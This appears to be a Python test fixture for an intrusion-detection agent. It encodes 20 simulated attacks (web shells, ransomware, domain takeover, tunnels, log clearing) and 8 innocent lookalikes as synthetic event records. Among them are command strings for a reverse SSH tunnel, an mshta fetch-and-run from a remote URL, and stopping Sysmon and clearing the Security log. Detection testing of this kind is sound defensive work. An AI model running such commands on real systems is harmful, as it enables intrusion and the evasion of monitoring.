"""20 attacks modelled on published AI-driven intrusions (Unit 42, Sophos ARTEX, WantToCry, Anthropic) and 8 innocent lookalikes.
Offline, stand-in for Haiku, field names of rare events are guesses. Usage (next to agent.py): python attacks20_ai.py [-v]"""
import os, sys
src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "attacks30_hard.py"), encoding="utf-8").read()
exec(src.split("# ---- A01-A06")[0]); ATTACKS.clear()
exec("class Range" + src.split("\nclass Range", 1)[1].split('\nif __name__ == "__main__":')[0])
def SMB(h, to, img=PS, pid=500): return N(h, img, IP[to], 445, pid)
def PW(h, who, by): return row(h, 4724, target_user="CORP\\" + who, subject_user="CORP\\" + by)
def DS(attr, obj, by): return row("DC", 5136, attribute=attr, object_dn=obj, subject_user="CORP\\" + by)
def CERT(who, name, ip): return row("DC", 4887, requester="CORP\\" + who, subject=name, ip_address=ip)
def SYNC(who): return row("DC", 4662, subject_user="CORP\\" + who, properties="1131f6aa-9c07-11d1-f79f-00c04fc2dcd2")
def LOCK(n=6, note=True): return [F("FILE", "System", "D:\\Shares\\Sales\\f%d.xlsx.wtc" % i, 4) for i in range(n)] + ([F("FILE", "System", "D:\\Shares\\Sales\\!want_to_cry.txt", 4)] if note else [])


attack("web", "B01 web shell, then the web server's password on the file server", {"WEB": ([500], []), "FILE": ([600], [])}, [X("/up/a.aspx", m="POST"), P("WEB", CMD, IIS, "cmd /c whoami"), P("WEB", CMD, IIS, "cmd /c net view")],
       [SMB("WEB", "FILE"), IN("FILE", "svc_web", 3, IP["WEB"]), P("FILE", V + "s.exe", WMI, pid=600, user="CORP\\svc_web")])
attack("web", "B02 web program itself talks out and in, no shell", {"WEB": ([500], [])}, [X("/up/a.aspx", m="POST"), N("WEB", IIS)], [SMB("WEB", "FILE", IIS), SMB("WEB", "SQL", IIS), SMB("WEB", "DC", IIS)] + sweep("WEB", IIS))
attack("impact", "B03 encrypts the shares from a workstation", PC, [IN("FILE", "ann", 3, IP["PC1"]), SMB("PC1", "FILE", V + "s.exe")], LOCK())
attack("impact", "B04 encrypts the shares from outside", {"FILE": ([], [])}, [BAD("FILE", "u%d" % i, E) for i in range(5)] + [IN("FILE", "ann", 3, E)], LOCK())
attack("impact", "B05 encrypts the shares, no note", PC, [IN("FILE", "ann", 3, IP["PC1"]), SMB("PC1", "FILE", V + "s.exe")], LOCK(12, False))
attack("domain", "B06 certificate in the DC's name, then all passwords", PC, [PW("DC", "svc_old", "ann"), row("DC", 4742, target_user="CORP\\WKS9$", dns_hostname="dc-host", subject_user="CORP\\svc_old")],
       [CERT("WKS9$", "dc-host", IP["PC1"]), IN("DC", "DC$", 3, IP["PC1"]), SYNC("DC$")], [N("PC1", PS)])
attack("domain", "B07 forged ticket, admin that does not exist", {"PC1": ([500], []), "DC": ([600], [])}, [P("PC1", PS, EXP, "powershell"), IN("DC", "itadm1n", 3, IP["PC1"])], [P("DC", PS, W + "wsmprovhost.exe", pid=600, user="CORP\\itadm1n")])
attack("domain", "B08 key added to an administrator account", PC, [DS("msDS-KeyCredentialLink", "CN=boss", "ann"), IN("DC", "boss", 3, IP["PC1"])], [N("PC1", PS)])
attack("domain", "B09 policy written over the network", {"PC1": ([500], [])}, [IN("DC", "boss", 3, IP["PC1"]), SMB("PC1", "DC")], [F("DC", "System", "C:\\Windows\\SYSVOL\\sysvol\\corp\\Policies\\{A}\\Machine\\Scripts\\Startup\\run.ps1", 4), DS("gPCMachineExtensionNames", "CN={A}", "boss")])
attack("domain", "B10 resets an administrator's password and logs in", {"PC1": ([500], []), "MGMT": ([600], [])}, [PW("DC", "boss2", "ann"), IN("MGMT", "boss2", 10, IP["PC1"]), P("MGMT", PS, EXP, pid=600, user="CORP\\boss2")], [N("PC1", PS)])
attack("tools", "B11 remote support program installed as a service", PC, [SV("PC1", "ScreenConnect Client", PF + "ScreenConnect Client\\ScreenConnect.ClientService.exe", "CORP\\ann")], [P("PC1", CMD, PF + "ScreenConnect Client\\ScreenConnect.ClientService.exe", "cmd /c net group \"domain admins\" /domain")])
attack("tools", "B12 SSH tunnel out of the management server", {"MGMT": ([500], [])}, [P("MGMT", W + "OpenSSH\\ssh.exe", CMD, "ssh -N -R 8443:10.0.0.10:3389 u@" + E)], [N("MGMT", W + "OpenSSH\\ssh.exe", E, 22)])
attack("tools", "B13 editor's remote tunnel", PC, [P("PC1", "C:\\Users\\ann\\Downloads\\code.exe", CMD, "code.exe tunnel --accept-server-license-terms")], [P("PC1", PS, "C:\\Users\\ann\\Downloads\\code.exe", "powershell"), N("PC1", "C:\\Users\\ann\\Downloads\\code.exe")])
attack("tools", "B14 stops the logging first", PC, [P("PC1", PS, WMI, "powershell"), P("PC1", W + "sc.exe", PS, "sc stop Sysmon64"), P("PC1", W + "wevtutil.exe", PS, "wevtutil cl Security")])
attack("agents", "B15 five ways in at the same moment", {"PC1": ([500], []), "PC2": ([501], []), "WEB": ([502], []), "SQL": ([503], []), "PRINT": ([504], [])}, [P("PC1", PS, PF + "Office\\WINWORD.EXE", "powershell -enc A"), N("PC1", PS),
       P("PC2", W + "mshta.exe", EXP, "mshta http://x/a.hta", 501), N("PC2", W + "mshta.exe", pid=501), P("WEB", CMD, IIS, "cmd /c whoami", 502), P("SQL", CMD, SQLS, "cmd /c dir", 503), P("PRINT", CMD, W + "spoolsv.exe", "cmd", 504)])
attack("agents", "B16 each machine does one small thing", {"PC1": ([500], []), "PC2": ([501], []), "PC3": ([502], [])}, [P("PC1", V + "a.exe", EXP), *[N("PC1", V + "a.exe", IP["PC2"], 445)]], [P("PC2", V + "b.exe", WMI, pid=501), L("PC2", V + "b.exe", 501)], [P("PC3", V + "c.exe", WMI, pid=502), N("PC3", V + "c.exe", pid=502)])
attack("agents", "B17 web server to domain controller in one look", {"WEB": ([500], []), "DC": ([600], ["Upd"])}, [X("/up/a.aspx", m="POST"), P("WEB", PS, IIS), IN("DC", "boss", 3, IP["WEB"]), P("DC", V + "s.exe", WMI, pid=600, user="CORP\\boss"), RUN("DC", "Upd", V + "s.exe"), F("DC", V + "s.exe", "C:\\Windows\\SYSVOL\\sysvol\\corp\\Policies\\{A}\\run.cmd", 600)])
attack("agents", "B18 a new outside address after every block", PC, [N("PC1", V + "s.exe", E)], [N("PC1", V + "s.exe", E2)], [N("PC1", V + "s.exe", "192.0.2.9")])
attack("agents", "B19 stays in three places on one server", {"FILE": ([500], ["One", "Two", "Three"])}, [P("FILE", V + "s.exe", WMI), RUN("FILE", "One", V + "s.exe"), TASK("FILE", "Two", V + "t.exe"), SV("FILE", "Three", V + "u.exe")])
attack("agents", "B20 encrypts within the first look", {"PC1": ([500], []), "FILE": ([600], [])}, [P("PC1", PS, PF + "Office\\WINWORD.EXE", "powershell -enc A"), P("FILE", V + "s.exe", WMI, pid=600)] + crypt("FILE", V + "s.exe", ".xlsx.LOCKED", 8, 600))
INNOCENT = [
    ("J01 computer renews its certificate", [CERT("PC5$", "pc5-host", IP["PC2"]), IN("DC", "PC5$", 3, IP["PC2"])]),
    ("J02 help desk resets a password", [PW("DC", "ann", "boss"), IN("PC1", "ann", 2, "-")]),
    ("J03 domain controllers copy passwords between them", [SYNC("DC$") for _ in range(3)]),
    ("J04 IT installs a remote support program", [SV("PC1", "ScreenConnect Client", PF + "ScreenConnect Client\\ScreenConnect.ClientService.exe"), P("PC1", PF + "ScreenConnect Client\\ScreenConnect.ClientService.exe", SVC)]),
    ("J05 employee saves many files on the share", [IN("FILE", "ann", 3, IP["PC1"])] + [F("FILE", "System", "D:\\Shares\\Sales\\r%d.xlsx" % i, 4) for i in range(25)]),
    ("J06 web program reads the database and the share", [N("WEB", IIS, IP["SQL"], 1433, 77), SMB("WEB", "FILE", IIS, 77)]),
    ("J07 administrator edits a policy from the management server", [IN("DC", "boss", 3, IP["MGMT"]), DS("versionNumber", "CN={A}", "boss")]),
    ("J08 engineer connects by SSH", [P("MGMT", W + "OpenSSH\\ssh.exe", CMD, "ssh boss@web-host"), N("MGMT", W + "OpenSSH\\ssh.exe", IP["WEB"], 22)]),
]
exec(src.split("\n# ----")[-1].split('\nif __name__')[1].join(["if __name__", ""]))
